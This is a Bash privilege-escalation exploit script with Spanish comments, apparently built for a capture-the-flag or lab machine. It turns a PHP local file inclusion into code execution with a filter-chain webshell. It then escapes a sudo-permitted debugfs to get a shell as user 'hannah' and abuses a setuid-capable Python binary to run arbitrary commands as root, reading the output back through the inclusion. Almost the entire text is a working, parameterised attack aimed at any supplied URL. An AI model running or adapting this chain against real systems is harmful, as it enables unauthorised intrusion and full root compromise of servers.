#!/usr/bin/env bash
# ============================================================================
#  privesc_root.sh - Escalada completa www-data -> hannah -> root
#
#  Vector:
#    1) sudo (hannah) NOPASSWD: /sbin/debugfs -w /opt/hannah_disk.img
#       - debugfs (lib ss) soporta escape "!cmd" => shell como hannah
#       - OJO: hay que usar "sudo -u hannah" (el run-as importa)
#    2) /opt/priv-python con cap_setuid=ep => os.setuid(0) => root
#
#  Todo se automatiza sin shell interactiva: el comando a ejecutar como root
#  viaja en base64 y su salida queda en /tmp/ROOTED.txt (leible por LFI).
#
#  Uso:
#     ./privesc_root.sh <url> <param_lfi> "<comandos_como_root>"
#  Ejemplo:
#     ./privesc_root.sh http://172.17.0.2/index.php studio "cat /root/root.txt"
# ============================================================================
set -euo pipefail

URL=${1:?Uso: $0 <url> <param_lfi> "<comando_root>"}
PARAM=${2:?Uso: $0 <url> <param_lfi> "<comando_root>"}
ROOTCMD=${3:?Uso: $0 <url> <param_lfi> "<comando_root>"}
GEN="${GEN:-/tmp/opencode/php_filter_chain_generator.py}"
RCE="${RCE:-./lfi_rce.sh}"

[[ -f "$GEN" ]] || curl -s -o "$GEN" --max-time 15 \
    https://raw.githubusercontent.com/synacktiv/php_filter_chain_generator/main/php_filter_chain_generator.py

echo "[*] [1/3] Escribiendo python setuid payload en /tmp/x.py ..."
PYCODE="import os; os.setuid(0); os.system(\"$ROOTCMD > /tmp/ROOTED.txt 2>&1\")"
PYB64=$(echo -n "$PYCODE" | base64 -w0)
"$RCE" "$URL" "$PARAM" "echo $PYB64 | base64 -d > /tmp/x.py" > /dev/null

echo "[*] [2/3] Escape de debugfs como hannah + ejecucion del payload..."
CHAIN=$(python3 "$GEN" --chain '<?= `bash -c "$_GET[x]"`;?>' 2>/dev/null \
        | grep -oE "php://filter[^\"' ]*" | head -1)
curl -s -m 30 -G "$URL" \
    --data-urlencode "$PARAM=$CHAIN" \
    --data-urlencode "x=printf '!/bin/bash\n/opt/priv-python /tmp/x.py\nexit\n' | sudo -n -u hannah /sbin/debugfs -w /opt/hannah_disk.img >/dev/null 2>&1"

sleep 2

echo "[*] [3/3] Leyendo resultado desde /tmp/ROOTED.txt ..."
curl -s --get --data-urlencode \
    "studio=php://filter/convert.base64-encode/resource=/tmp/ROOTED.txt" "$URL" \
    | sed -n '/<main/,/<\/main>/p' | tr -d ' \n' \
    | sed 's/<mainclass="content">//; s|</main>||' | base64 -d
